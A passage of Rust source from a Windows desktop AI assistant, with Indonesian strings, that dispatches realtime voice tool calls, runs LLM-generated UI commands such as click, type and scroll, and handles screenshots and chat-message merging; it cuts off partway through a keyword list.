            Ok(format!("Scroll {} {}.", dir, amount))
        }
        DslCommand::Key(k) => {
            win::send_keys(k)?;
            Ok(format!("Tombol '{}' dikirim.", k))
        }
        _ => Ok(desc),
    };
    match drive_res {
        Ok(msg) => {
            tokio::time::sleep(Duration::from_millis(90)).await;
            Ok(append_verify(msg, before_thumb, &svc.screen_ring))
        }
        Err(e) => Err(e),
    }
}

pub(crate) fn normalize_realtime_act_element_args(
    args: &Map<String, Value>,
) -> Map<String, Value> {
    let mut m = args.clone();
    if !m.contains_key("elem_id") {
        if let Some(id_val) = m.get("id").cloned() {
            m.insert("elem_id".to_string(), id_val);
        }
    }
    if let Some(delta) = m.get("delta").and_then(|v| v.as_i64()) {
        if !m.contains_key("amount") {
            m.insert("amount".to_string(), json!(delta.unsigned_abs().max(1)));
        }
        if !m.contains_key("dir")
            && m.get("action")
                .and_then(|v| v.as_str())
                .is_some_and(|a| a.eq_ignore_ascii_case("scroll"))
        {
            m.insert(
                "dir".to_string(),
                Value::String(if delta < 0 { "up" } else { "down" }.to_string()),
            );
        }
    }
    m
}

pub(crate) fn parse_realtime_instant_action(
    args: &serde_json::Value,
) -> Option<crate::logic::intent::InstantDesktopAction> {
    use crate::logic::intent::InstantDesktopAction;
    let raw = args
        .get("command")
        .or_else(|| args.get("text"))
        .or_else(|| args.get("action"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim();
    if raw.is_empty() {
        return None;
    }
    let pages = args
        .get("pages")
        .and_then(|v| v.as_f64())
        .map(|p| (p as f32).clamp(0.25, 10.0))
        .unwrap_or(1.0);
    let dir_arg = args
        .get("dir")
        .and_then(|v| v.as_str())
        .map(|d| d.trim().to_ascii_lowercase())
        .filter(|d| matches!(d.as_str(), "up" | "down" | "left" | "right"));
    let low = raw.to_ascii_lowercase().replace('-', "_");
    match low.as_str() {
        "next_tab" | "tab_next" => Some(InstantDesktopAction::NextTab),
        "prev_tab" | "previous_tab" | "tab_prev" => Some(InstantDesktopAction::PrevTab),
        "new_tab" | "open_tab" => Some(InstantDesktopAction::NewTab),
        "close_tab" => Some(InstantDesktopAction::CloseTab),
        "zoom_in" => Some(InstantDesktopAction::ZoomIn),
        "zoom_out" => Some(InstantDesktopAction::ZoomOut),
        "zoom_reset" => Some(InstantDesktopAction::ZoomReset),
        "back" | "nav_back" => Some(InstantDesktopAction::NavBack),
        "forward" | "nav_forward" => Some(InstantDesktopAction::NavForward),
        "reload" | "refresh" => Some(InstantDesktopAction::Reload),
        "find" | "find_in_page" => Some(InstantDesktopAction::FindInPage),
        "maximize" | "full_screen" | "fullscreen" | "maximize_window" => {
            Some(InstantDesktopAction::MaximizeWindow)
        }
        "minimize" | "minimize_window" => Some(InstantDesktopAction::MinimizeWindow),
        "restore" | "restore_window" | "unmaximize" => {
            Some(InstantDesktopAction::RestoreWindow)
        }
        "stop" | "stop_all" | "cancel" => Some(InstantDesktopAction::StopAll),
        "repeat" | "repeat_last" => Some(InstantDesktopAction::RepeatLast { scale: pages }),
        "scroll" => Some(InstantDesktopAction::Scroll {
            dir: dir_arg.unwrap_or_else(|| "down".to_string()),
            pages,
        }),
        "scroll_up" => Some(InstantDesktopAction::Scroll {
            dir: "up".to_string(),
            pages,
        }),
        "scroll_down" => Some(InstantDesktopAction::Scroll {
            dir: "down".to_string(),
            pages,
        }),
        "scroll_left" => Some(InstantDesktopAction::Scroll {
            dir: "left".to_string(),
            pages,
        }),
        "scroll_right" => Some(InstantDesktopAction::Scroll {
            dir: "right".to_string(),
            pages,
        }),
        _ => crate::logic::intent::parse_instant_desktop_action(raw).map(|act| match act {
            InstantDesktopAction::Scroll { dir, pages: parsed_p } => InstantDesktopAction::Scroll {
                dir: dir_arg.unwrap_or(dir),
                pages: if args.get("pages").is_some() { pages } else { parsed_p },
            },
            other => other,
        }),
    }
}

/// Dispatches tool calls coming from the Gemini Live / OpenAI Realtime duplex voice loop.
pub async fn execute_realtime_tool(
    svc: &BackendServices,
    name: &str,
    args: &serde_json::Value,
) -> String {
    let canon_name = match name.trim().to_ascii_lowercase().as_str() {
        "open_app" | "open_application" | "launch_app" | "run_app" | "start_app" => "open_app",
        "open_tab" | "open_url" | "open_website" | "open_site" => "open_tab",
        "focus_window" | "switch_window" | "activate_window" => "focus_window",
        "list_windows" | "get_windows" | "open_windows" => "list_windows",
        "draw_guide" => "draw_guide",
        "clear_guide" => "clear_guide",
        "act_element" => "act_element",
        "click_target" => "click_target",
        "instant_action" => "instant_action",
        "inspect_screen" => "inspect_screen",
        "run_desktop_task" => "run_desktop_task",
        "delegate_task" => "delegate_task",
        _ => name.trim(),
    };
    let map = args.as_object().cloned().unwrap_or_default();
    let args_preview: String = args.to_string().chars().take(180).collect();
    crate::backend::logfile::append(&format!(
        "[live][tool_call] name={} args={}",
        canon_name, args_preview
    ));
    let res = match canon_name {
        "open_app" => {
            let mut m = map;
            if m.get("app")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .unwrap_or("")
                .is_empty()
            {
                for alias in ["name", "app_name", "application", "target", "query"] {
                    if let Some(val) = m
                        .get(alias)
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(str::to_string)
                    {
                        m.insert("app".to_string(), Value::String(val));
                        break;
                    }
                }
            }
            execute_tool_ext(svc, "open_app", &m, false, None).await
        }
        "open_tab" => {
            let mut m = map;
            if m.get("site")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .unwrap_or("")
                .is_empty()
            {
                for alias in ["url", "website", "target", "query"] {
                    if let Some(val) = m
                        .get(alias)
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(str::to_string)
                    {
                        m.insert("site".to_string(), Value::String(val));
                        break;
                    }
                }
            }
            execute_tool_ext(svc, "open_tab", &m, false, None).await
        }
        "focus_window" => {
            let mut m = map;
            if m.get("target")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .unwrap_or("")
                .is_empty()
            {
                for alias in ["app", "name", "window", "title"] {
                    if let Some(val) = m
                        .get(alias)
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(str::to_string)
                    {
                        m.insert("target".to_string(), Value::String(val));
                        break;
                    }
                }
            }
            execute_tool_ext(svc, "focus_window", &m, false, None).await
        }
        "draw_guide" => execute_tool_ext(svc, "draw_guide", &map, false, None).await,
        "clear_guide" => execute_tool_ext(svc, "clear_guide", &map, false, None).await,
        "act_element" => {
            let norm = normalize_realtime_act_element_args(&map);
            let r = execute_tool_ext(svc, "desktop_action", &norm, false, None).await;
            if svc.store.get_settings().dive_mode {
                let lbl = match &r {
                    Ok(s) => format_dive_cursor_summary(s, true),
                    Err(e) => format_dive_cursor_summary(e, false),
                };
                svc.guide_overlay.set_pointer_done_here(lbl, r.is_ok());
            } else {
                svc.guide_overlay.hide_pointer();
            }
            r
        }
        "click_target" => {
            let mut m = map;
            let action = m
                .get("action")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .unwrap_or("click")
                .to_string();
            m.insert("action".to_string(), Value::String(action));
            let r = execute_tool_ext(svc, "desktop_action", &m, false, None).await;
            if svc.store.get_settings().dive_mode {
                let lbl = match &r {
                    Ok(s) => format_dive_cursor_summary(s, true),
                    Err(e) => format_dive_cursor_summary(e, false),
                };
                svc.guide_overlay.set_pointer_done_here(lbl, r.is_ok());
            } else {
                svc.guide_overlay.hide_pointer();
            }
            r
        }
        "instant_action" => {
            if let Some(act) = parse_realtime_instant_action(args) {
                execute_instant_desktop_action_inner(svc, &act, true)
            } else {
                let text = args
                    .get("command")
                    .or_else(|| args.get("text"))
                    .or_else(|| args.get("action"))
                    .and_then(|v| v.as_str())
                    .unwrap_or("");
                Err(format!("Perintah instan '{}' tidak dikenali.", text))
            }
        }
        "inspect_screen" => {
            let include_elements = args
                .get("include_elements")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let _ = svc.screen_ring.capture_now_if_stale(250);
            if !include_elements {
                let wins = tokio::task::spawn_blocking(system::list_visible_windows_info)
                    .await
                    .unwrap_or_default();
                let win_line = wins
                    .iter()
                    .take(10)
                    .map(|(_, stem, title)| {
                        format!("[{}] {}", stem, title.chars().take(42).collect::<String>())
                    })
                    .collect::<Vec<_>>()
                    .join(" | ");
                Ok(format!(
                    "Frame layar terbaru sudah dikirim. Jendela terbuka: {}",
                    if win_line.is_empty() {
                        "(kosong)".to_string()
                    } else {
                        win_line
                    }
                ))
            } else {
                let mut m = map;
                m.entry("max_items".to_string()).or_insert_with(|| json!(40));
                execute_tool_ext(svc, "screen_inspect", &m, false, None).await
            }
        }
        "run_desktop_task" | "delegate_task" => {
            let task = args
                .get("task")
                .or_else(|| args.get("prompt"))
                .or_else(|| args.get("query"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .trim()
                .to_string();
            if task.is_empty() {
                return "Tugas kosong.".to_string();
            }
            let cancel = svc.realtime_live.current_stop_flag();
            if cancel.load(Ordering::SeqCst) {
                return "Sesi suara dihentikan.".to_string();
            }
            // Run synchronously on SelaBar's full Router/Agent + Dexter-1 executor with `silent = true`
            // so local TTS never talks over Gemini Live, while live execution steps stream cleanly to the UI.
            let out = execute_command_inner(
                svc,
                &task,
                &[],
                true,
                RouterSurface::Voice,
                None,
                None,
                Some(cancel),
                false,
            )
            .await;
            let summary = out.text.trim();
            let final_out = if summary.is_empty() {
                if out.ok {
                    "Selesai dikerjakan.".to_string()
                } else {
                    "Gagal menjalankan tugas.".to_string()
                }
            } else {
                summary.to_string()
            };
            crate::backend::logfile::append(&format!(
                "[live][tool_res] name={} ok={} cmd=\"{}\" out=\"{}\"",
                canon_name,
                out.ok,
                out.cmd.chars().take(100).collect::<String>(),
                final_out.chars().take(140).collect::<String>()
            ));
            return final_out;
        }
        other => execute_tool_ext(svc, other, &map, false, None).await,
    };

    let out = match res {
        Ok(msg) => msg,
        Err(e) => format!("Gagal: {}", e),
    };
    crate::backend::logfile::append(&format!(
        "[live][tool_res] name={} out=\"{}\"",
        canon_name,
        out.chars().take(160).collect::<String>()
    ));
    out
}

/// Captures UIA element table + optional hot screenshot, streams DSL commands from the LLM,
/// and executes each command immediately as soon as its newline arrives.
pub async fn run_streaming_dsl_task(
    svc: &BackendServices,
    goal: &str,
    cancel: Arc<AtomicBool>,
) -> Result<String, String> {
    svc.guide_overlay.ensure_window_started(svc.ui.clone());
    svc.voice.hotkeys.set_escape_captured(true);
    svc.guide_overlay.set_pointer_thinking_here("Menganalisis layar...");

    let table = tokio::task::spawn_blocking(|| ui_auto::capture_element_table(None, 80))
        .await
        .unwrap_or_default();
    svc.screen_ring.update_uia_hash(table.hash);

    let s = svc.store.get_settings();
    let frame_jpeg = if s.ai_screen_stream_enabled {
        svc.screen_ring
            .capture_now_if_stale(500)
            .or_else(|| svc.screen_ring.latest_frame())
            .map(|f| f.jpeg_bytes)
    } else {
        None
    };

    let sys_prompt = "Kamu adalah eksekutor UI desktop adaptif super cepat (seperti Freefall). Balas HANYA perintah DSL satu baris per langkah (tanpa penjelasan/markdown):\n\
         PRESS #<id> | CLICK #<id> | TYPE #<id> \"teks\" | FOCUS #<id> | CLICK x y | SCROLL up|down 4 | KEY enter | GUIDE #<id> \"label\" | GUIDE_CLEAR | POINT \"deskripsi\" | WAIT 200 | DONE \"ringkasan singkat\"\n\
         Gunakan GUIDE otomatis jika pengguna meminta ditunjukkan/dijelaskan, dan PRESS/CLICK/TYPE/SCROLL jika pengguna meminta dieksekusi.";
    let user_prompt = format!(
        "Tujuan pengguna: {}\n\nElemen UI aktif:\n{}",
        goal.trim(),
        table.format_for_llm(5000)
    );

    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<crate::logic::line_dsl::DslCommand>();
    let store_c = svc.store.clone();
    let cancel_c = Arc::clone(&cancel);
    let stream_handle = svc.rt.spawn(async move {
        crate::logic::router::chat_stream_lines(
            &store_c,
            sys_prompt,
            &user_prompt,
            frame_jpeg.as_deref(),
            tx,
            Some(cancel_c),
        )
        .await
    });

    let mut logs = Vec::new();
    let mut last_err: Option<String> = None;
    let mut ran_any = false;
    while let Some(cmd) = rx.recv().await {
        if cancel.load(Ordering::Relaxed) {
            break;
        }
        ran_any = true;
        match dispatch_dsl_command(
            svc,
            &cmd,
            &table,
            &s.dn_ai_access_mode,
            &s.ai_control_mode,
            "SelaBar Stream",
        )
        .await
        {
            Ok(msg) => {
                if !msg.trim().is_empty() {
                    logs.push(msg);
                }
            }
            Err(e) => {
                last_err = Some(e.clone());
                logs.push(format!("Gagal: {}", e));
                break;
            }
        }
    }

    svc.guide_overlay.hide_pointer();
    let stream_res = stream_handle
        .await
        .map_err(|e| format!("stream task panicked: {}", e))?;

    if !ran_any {
        return match stream_res {
            Ok(txt) if !txt.trim().is_empty() => Ok(txt),
            Ok(_) => Err("Tidak ada perintah UI yang dihasilkan.".to_string()),
            Err(e) => Err(e),
        };
    }

    if let Some(err) = last_err {
        if logs.len() <= 1 {
            return Err(err);
        }
    }
    Ok(logs.last().cloned().unwrap_or_else(|| "Selesai.".to_string()))
}

fn is_quick_streaming_ui_goal(text: &str) -> bool {
    let low = text.trim().to_lowercase();
    if low.len() < 4 || low.len() > 140 || low.contains('?') {
        return false;
    }
    for bad in ["apa ", "bagaimana ", "kenapa ", "mengapa ", "jelaskan ", "cari file", "web ", "berita", "cuaca", "kurs", "jadwal", "todo", "reminder"] {
        if low.starts_with(bad) || low.contains(bad) {
            return false;
        }
    }
    [
        "klik tombol ",
        "klik ",
        "pencet ",
        "tekan tombol ",
        "tunjukkan ",
        "sorot ",
        "guide ke ",
        "click ",
        "highlight ",
    ]
    .iter()
    .any(|p| low.starts_with(p))
}

#[allow(clippy::too_many_arguments)]
async fn execute_command_inner(
    svc: &BackendServices,
    text: &str,
    attachments: &[PastedAttachment],
    silent: bool,
    surface: RouterSurface,
    ask_run_id: Option<u64>,
    session_id: Option<String>,
    cancel: Option<Arc<AtomicBool>>,
    skip_external_bridges: bool,
) -> ExecutionOutput {
    let trimmed = text.trim();
    let dive_mode = svc.store.get_settings().dive_mode && surface != RouterSurface::Conversation;
    if (trimmed.is_empty() && attachments.is_empty()) || is_cancelled(&cancel) {
        if dive_mode {
            svc.guide_overlay.hide_pointer();
        }
        return ExecutionOutput {
            text: String::new(),
            cmd: String::new(),
            cmd_ok: None,
            ok: true,
        };
    }

    if attachments.is_empty() {
        if let Some(instant) = crate::logic::intent::parse_instant_desktop_action(trimmed) {
            let is_stop = matches!(instant, crate::logic::intent::InstantDesktopAction::StopAll);
            let is_scroll = matches!(instant, crate::logic::intent::InstantDesktopAction::Scroll { .. });
            match execute_instant_desktop_action_inner(svc, &instant, true) {
                Ok(msg) => {
                    let display_msg = if dive_mode {
                        format_dive_cursor_summary(&msg, true)
                    } else {
                        msg
                    };
                    if dive_mode && !is_stop && !is_scroll {
                        svc.guide_overlay
                            .set_pointer_done_here(&display_msg, true);
                    }
                    if !is_stop {
                        if surface == RouterSurface::Voice {
                            set_voice_ui_if_active(svc, &cancel, "Selesai", &display_msg, None);
                        }
                        if !dive_mode || surface == RouterSurface::Voice {
                            say_if_enabled_cancellable(svc, silent, &cancel, &display_msg);
                        }
                    }
                    return ExecutionOutput {
                        text: display_msg,
                        cmd: "instant_action".to_string(),
                        cmd_ok: Some(true),
                        ok: true,
                    };
                }
                Err(err) => {
                    let display_err = if dive_mode {
                        format_dive_cursor_summary(&err, false)
                    } else {
                        err
                    };
                    if dive_mode {
                        svc.guide_overlay
                            .set_pointer_done_here(&display_err, false);
                    }
                    return ExecutionOutput {
                        text: display_err,
                        cmd: "instant_action".to_string(),
                        cmd_ok: Some(false),
                        ok: false,
                    };
                }
            }
        }
    }

    if attachments.is_empty() && prefer_local_parser(surface) {
        if let Some(mut out) = try_local_voice_instant(svc, trimmed, silent, &cancel).await {
            if dive_mode {
                let short_pill = format_dive_cursor_summary(&out.text, out.ok);
                svc.guide_overlay
                    .set_pointer_done_here(&short_pill, out.ok);
                out.text = short_pill;
            }
            return out;
        }
    }

    // Never hijack Dive mode OR Live Voice (Hybrid / Local Live) into legacy single-shot UIA
    // `run_streaming_dsl_task` — always use Vision-First `run_agent_loop` with norm1000/Dexter-1
    // and minimal-PowerShell guards!
    let in_live_voice = surface == RouterSurface::Voice
        && (svc.voice.hotkeys.is_live() || svc.realtime_live.is_active());
    if attachments.is_empty()
        && !dive_mode
        && !in_live_voice
        && svc.store.get_settings().ai_streaming_actions
        && is_quick_streaming_ui_goal(trimmed)
    {
        let c = cancel
            .clone()
            .unwrap_or_else(|| Arc::new(AtomicBool::new(false)));
        if let Ok(msg) = run_streaming_dsl_task(svc, trimmed, c).await {
            if !msg.trim().is_empty() {
                set_voice_ui_if_active(svc, &cancel, "Selesai", &msg, None);
                say_if_enabled_cancellable(svc, silent, &cancel, &msg);
                return ExecutionOutput {
                    text: msg,
                    cmd: "streaming_dsl".to_string(),
                    cmd_ok: Some(true),
                    ok: true,
                };
            }
        }
    }

    if !skip_external_bridges && attachments.is_empty() {
        let s = svc.store.get_settings();
        if s.openbot_enabled && s.openbot_route_chat {
            if let Some(rid) = ask_run_id {
                svc.ui.send(UiEvent::AskHarnessStep {
                    run_id: rid,
                    step_label: "Meneruskan ke agent OpenBot…".to_string(),
                    cmd_display: Some("openbot".to_string()),
                    done: false,
                    ok: true,
                });
            }
            match crate::backend::integrations::run_openbot_task(
                &svc.store,
                trimmed,
                cancel.as_ref(),
            )
            .await
            {
                Ok(reply) if !reply.trim().is_empty() => {
                    let clean_reply = crate::logic::router::clean_markdown(&reply);
                    let display_reply = if dive_mode {
                        format_dive_cursor_summary(&clean_reply, true)
                    } else {
                        clean_reply
                    };
                    if dive_mode {
                        svc.guide_overlay.set_pointer_done_here(&display_reply, true);
                    }
                    if let Some(rid) = ask_run_id {
                        svc.ui.send(UiEvent::AskHarnessStep {
                            run_id: rid,
                            step_label: "Selesai via OpenBot".to_string(),
                            cmd_display: Some("openbot".to_string()),
                            done: true,
                            ok: true,
                        });
                    }
                    if surface == RouterSurface::Voice {
                        set_voice_ui_if_active(svc, &cancel, "Selesai", &display_reply, None);
                    }
                    if !dive_mode || surface == RouterSurface::Voice {
                        say_if_enabled_cancellable(svc, silent, &cancel, &display_reply);
                    }
                    return ExecutionOutput {
                        text: display_reply,
                        cmd: "openbot".to_string(),
                        cmd_ok: Some(true),
                        ok: true,
                    };
                }
                Ok(_) => {}
                Err(_err) => {
                    if is_cancelled(&cancel) {
                        return cancelled_output();
                    }
                    if let Some(rid) = ask_run_id {
                        svc.ui.send(UiEvent::AskHarnessStep {
                            run_id: rid,
                            step_label: "OpenBot offline, fallback ke AI SelaBar…".to_string(),
                            cmd_display: Some("openbot (fallback)".to_string()),
                            done: true,
                            ok: false,
                        });
                    }
                }
            }
        }
    }

    handle_ai_text_internal(
        svc,
        trimmed,
        attachments,
        silent,
        surface,
        ask_run_id,
        session_id,
        cancel,
    )
    .await
}

async fn try_local_voice_instant(
    svc: &BackendServices,
    trimmed: &str,
    silent: bool,
    cancel: &Option<Arc<AtomicBool>>,
) -> Option<ExecutionOutput> {
    if is_cancelled(cancel) {
        return None;
    }
    let dive_mode = svc.store.get_settings().dive_mode;
    let local = parse_local_action(trimmed)?;
    let cmd_lbl = intent_cmd_label(&local);
    let msg = run_deterministic_intent_ext(svc, local, silent || dive_mode, None)
        .await
        .ok()?;
    let display_msg = if dive_mode {
        let short = format_dive_cursor_summary(&msg, true);
        say_if_enabled_cancellable(svc, silent, cancel, &short);
        short
    } else {
        msg
    };
    set_voice_ui_if_active(svc, cancel, "Selesai", &display_msg, None);
    let has_cmd = !cmd_lbl.is_empty();
    Some(ExecutionOutput {
        text: display_msg,
        cmd: cmd_lbl,
        cmd_ok: if has_cmd { Some(true) } else { None },
        ok: true,
    })
}

pub(crate) fn compact_old_snapshot_observations(messages: &mut [Value], keep_recent_msgs: usize) {
    let cutoff = messages.len().saturating_sub(keep_recent_msgs);
    for msg in messages.iter_mut().take(cutoff) {
        let Some(obj) = msg.as_object_mut() else {
            continue;
        };
        let role = obj.get("role").and_then(|v| v.as_str()).unwrap_or("");
        if role != "tool" && role != "user" {
            continue;
        }
        let Some(content) = obj.get("content").and_then(|v| v.as_str()) else {
            continue;
        };
        let is_snap = content.len() > 750
            && (content.contains("@b1 [")
                || content.contains("--- Snapshot Terbaru ---")
                || content.contains("[HASIL browser_snapshot]"));
        if is_snap {
            let header = content.lines().take(2).collect::<Vec<_>>().join(" | ");
            obj.insert(
                "content".to_string(),
                Value::String(format!(
                    "{}\n[Snapshot lama diringkas; gunakan @bN dari snapshot terbaru.]",
                    header
                )),
            );
        }
    }
}

fn physical_screen_rect_for_svc(svc: &BackendServices) -> (i32, i32, i32, i32) {
    if let Some(frame) = svc.screen_ring.latest_frame() {
        if frame.screen_w > 0 && frame.screen_h > 0 {
            return (frame.screen_x, frame.screen_y, frame.screen_w, frame.screen_h);
        }
    }
    let _dpi = crate::backend::screen_ring::PhysicalPixels::enter();
    unsafe {
        let sw = windows::Win32::UI::WindowsAndMessaging::GetSystemMetrics(
            windows::Win32::UI::WindowsAndMessaging::SM_CXSCREEN,
        )
        .max(640);
        let sh = windows::Win32::UI::WindowsAndMessaging::GetSystemMetrics(
            windows::Win32::UI::WindowsAndMessaging::SM_CYSCREEN,
        )
        .max(480);
        (0, 0, sw, sh)
    }
}

pub(crate) fn map_norm1000_to_screen_px(
    nx: i64,
    ny: i64,
    screen_rect: (i32, i32, i32, i32),
) -> Option<(i32, i32)> {
    let (rx, ry, rw, rh) = screen_rect;
    if rw <= 0 || rh <= 0 || !(0..=1000).contains(&nx) || !(0..=1000).contains(&ny) {
        return None;
    }
    let px = rx
        + ((nx as f64 / 1000.0) * (rw - 1).max(0) as f64)
            .round()
            .clamp(0.0, (rw - 1).max(0) as f64) as i32;
    let py = ry
        + ((ny as f64 / 1000.0) * (rh - 1).max(0) as f64)
            .round()
            .clamp(0.0, (rh - 1).max(0) as f64) as i32;
    Some((px, py))
}

fn capture_screen_data_url(svc: &BackendServices) -> Option<(String, i32, i32)> {
    use base64::Engine as _;
    let frame = svc.screen_ring.capture_now_if_stale(140)?;
    if frame.jpeg_bytes.is_empty() || frame.screen_w <= 0 || frame.screen_h <= 0 {
        return None;
    }
    let data_url = format!(
        "data:image/jpeg;base64,{}",
        base64::engine::general_purpose::STANDARD.encode(&frame.jpeg_bytes)
    );
    Some((data_url, frame.screen_w, frame.screen_h))
}

fn capture_screen_observation_msg(svc: &BackendServices, caption: &str) -> Option<Value> {
    let (data_url, sw, sh) = capture_screen_data_url(svc)?;
    let txt = format!(
        "{} [Layar {}x{}, grid koordinat norm_x/norm_y 0..1000]",
        caption, sw, sh
    );
    Some(json!({
        "role": "user",
        "content": [
            { "type": "text", "text": txt },
            { "type": "image_url", "image_url": { "url": data_url } }
        ]
    }))
}

/// Merges a Turn-0 screenshot into the existing `user_msg` so strict OpenAI/Anthropic/Gemini
/// routers NEVER see two consecutive `role: "user"` messages.
pub(crate) fn merge_screen_into_user_msg(
    user_msg: &mut Value,
    caption: &str,
    data_url: &str,
    screen_w: i32,
    screen_h: i32,
) {
    let screen_txt = format!(
        "{} [Layar {}x{}, grid koordinat norm_x/norm_y 0..1000]",
        caption, screen_w, screen_h
    );
    let img_part = json!({ "type": "image_url", "image_url": { "url": data_url } });
    if let Some(obj) = user_msg.as_object_mut() {
        match obj.get_mut("content") {
            Some(Value::Array(parts)) => {
                parts.push(json!({ "type": "text", "text": screen_txt }));
                parts.push(img_part);
            }
            Some(Value::String(s)) => {
                let combined = format!("{}\n\n{}", s, screen_txt);
                obj.insert(
                    "content".to_string(),
                    json!([
                        { "type": "text", "text": combined },
                        img_part
                    ]),
                );
            }
            _ => {
                obj.insert(
                    "content".to_string(),
                    json!([
                        { "type": "text", "text": screen_txt },
                        img_part
                    ]),
                );
            }
        }
    }
}

/// Pushes a `role: "user"` message onto `messages`, merging into the trailing `user` message
/// when `messages.last()` already has `role == "user"` so strict OpenAI/Anthropic/Gemini routers
/// never see consecutive `role: "user"` turns.
pub(crate) fn push_or_merge_user_message(messages: &mut Vec<Value>, next_msg: Value) {
    let is_next_user = next_msg.get("role").and_then(|r| r.as_str()) == Some("user");
    let is_last_user = messages
        .last()
        .and_then(|m| m.get("role"))
        .and_then(|r| r.as_str())
        == Some("user");
    if !is_next_user || !is_last_user {
        messages.push(next_msg);
        return;
    }

    let next_content = next_msg
        .get("content")
        .cloned()
        .unwrap_or(Value::String(String::new()));
    let Some(prev_obj) = messages.last_mut().and_then(|m| m.as_object_mut()) else {
        messages.push(next_msg);
        return;
    };

    let prev_content = prev_obj
        .remove("content")
        .unwrap_or(Value::String(String::new()));

    let merged = match (prev_content, next_content) {
        (Value::String(p), Value::String(n)) => {
            if p.trim().is_empty() {
                Value::String(n)
            } else if n.trim().is_empty() {
                Value::String(p)
            } else {
                Value::String(format!("{}\n\n{}", p, n))
            }
        }
        (Value::Array(mut parts), Value::String(n)) => {
            if !n.trim().is_empty() {
                parts.push(json!({ "type": "text", "text": n }));
            }
            Value::Array(parts)
        }
        (Value::String(p), Value::Array(next_parts)) => {
            let mut parts = Vec::with_capacity(next_parts.len() + 1);
            if !p.trim().is_empty() {
                parts.push(json!({ "type": "text", "text": p }));
            }
            parts.extend(next_parts);
            Value::Array(parts)
        }
        (Value::Array(mut parts), Value::Array(next_parts)) => {
            parts.extend(next_parts);
            Value::Array(parts)
        }
        (Value::Null, other) => other,
        (other, Value::Null) => other,
        (p, n) => {
            let ps = p.as_str().map(str::to_string).unwrap_or_else(|| p.to_string());
            let ns = n.as_str().map(str::to_string).unwrap_or_else(|| n.to_string());
            Value::String(format!("{}\n\n{}", ps, ns))
        }
    };
    prev_obj.insert("content".to_string(), merged);
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum VisionErrorDisposition {
    /// Error is unrelated to images; do not strip images or disable vision.
    NotImageRelated,
    /// Error explicitly indicates image/vision/multimodal/media rejection by the provider/model.
    ExplicitImageRejection,
    /// Ambiguous HTTP 400/422 while images are present: probe-retry with images stripped,
    /// and ONLY permanently disable `vision_obs_enabled` if the stripped retry succeeds.
    ProbeRetryWithoutImages,
}

pub(crate) fn classify_vision_turn_error(err: &str, has_imgs: bool) -> VisionErrorDisposition {
    if !has_imgs {
        return VisionErrorDisposition::NotImageRelated;
    }
    let low = err.to_ascii_lowercase();
    let explicit = low.contains("image")
        || low.contains("vision")
        || low.contains("multimodal")
        || low.contains("media")
        || low.contains("unsupported mime")
        || low.contains("invalid_image")
        || low.contains("image_url")
        || low.contains("does not support image")
        || low.contains("expected string")
        || (low.contains("content")
            && (low.contains("array") || low.contains("part") || low.contains("type")));
    if explicit {
        return VisionErrorDisposition::ExplicitImageRejection;
    }
    if low.contains("http 400") || low.contains("http 422") {
        return VisionErrorDisposition::ProbeRetryWithoutImages;
    }
    VisionErrorDisposition::NotImageRelated
}

pub(crate) fn messages_contain_image(messages: &[Value]) -> bool {
    messages.iter().any(|msg| {
        msg.get("content")
            .and_then(|c| c.as_array())
            .is_some_and(|parts| {
                parts
                    .iter()
                    .any(|p| p.get("type").and_then(|t| t.as_str()) == Some("image_url"))
            })
    })
}

pub(crate) fn compact_old_image_observations(messages: &mut [Value], keep_recent_images: usize) {
    let mut img_indices: Vec<usize> = Vec::new();
    for (idx, msg) in messages.iter().enumerate() {
        let Some(parts) = msg.get("content").and_then(|c| c.as_array()) else {
            continue;
        };
        if parts
            .iter()
            .any(|p| p.get("type").and_then(|t| t.as_str()) == Some("image_url"))
        {
            img_indices.push(idx);
        }
    }
    if img_indices.len() <= keep_recent_images {
        return;
    }
    let drop_n = img_indices.len() - keep_recent_images;
    for &idx in img_indices.iter().take(drop_n) {
        if let Some(obj) = messages[idx].as_object_mut() {
            let text_only = obj
                .get("content")
                .and_then(|c| c.as_array())
                .map(|parts| {
                    parts
                        .iter()
                        .filter_map(|p| {
                            if p.get("type").and_then(|t| t.as_str()) == Some("text") {
                                p.get("text").and_then(|s| s.as_str())
                            } else {
                                None
                            }
                        })
                        .collect::<Vec<_>>()
                        .join("\n")
                })
                .unwrap_or_default();
            let compact = if text_only.trim().is_empty() {
                "[Screenshot lama diringkas]".to_string()
            } else {
                // Preserve full user prompt text (up to 4000 chars) while dropping old image bytes.
                format!(
                    "{} [Screenshot lama diringkas]",
                    text_only.chars().take(4000).collect::<String>()
                )
            };
            obj.insert("content".to_string(), Value::String(compact));
        }
    }
}

fn strip_all_message_images(messages: &mut [Value]) {
    compact_old_image_observations(messages, 0);
}

pub(crate) fn should_attach_turn0_screenshot(
    text: &str,
    dive_mode: bool,
    live_voice_screen_stream: bool,
) -> bool {
    if dive_mode || prompt_targets_current_screen(text) {
        return true;
    }
    if live_voice_screen_stream {
        let low = text.trim().to_ascii_lowercase();
        const LIVE_DEICTICS: &[&str] = &[
            "ini", "itu", "sini", "situ", "lihat", "liat", "baca", "jelasin", "jelaskan",
            "bantu", "error", "eror", "kode", "code", "gambar", "foto", "grafik", "diagram",
            "tabel", "slide", "video", "youtube", "website", "situs", "tombol", "menu",
            "tab ", "aplikasi", "jendela", "window", "profil", "profile", "akun", "account",
            "masuk", "login", "sign in", "log in", "ganti", "pindah", "buka", "pencet",
            "tekan", "tap", "ketik", "zoom", "chrome", "phi", "edge", "firefox", "zen",
            "kiri", "kanan", "atas", "bawah", "tengah", "kotak", "ikon", "icon", "warna",
            "ungu", "biru", "merah", "hijau", "hitam", "putih", "guest", "tamu",
            // English action/UI phrasing emitted when Hybrid Gemini Live summarizes user turns
            "select", "pick", "choose", "switch", "open", "click", "press", "type",
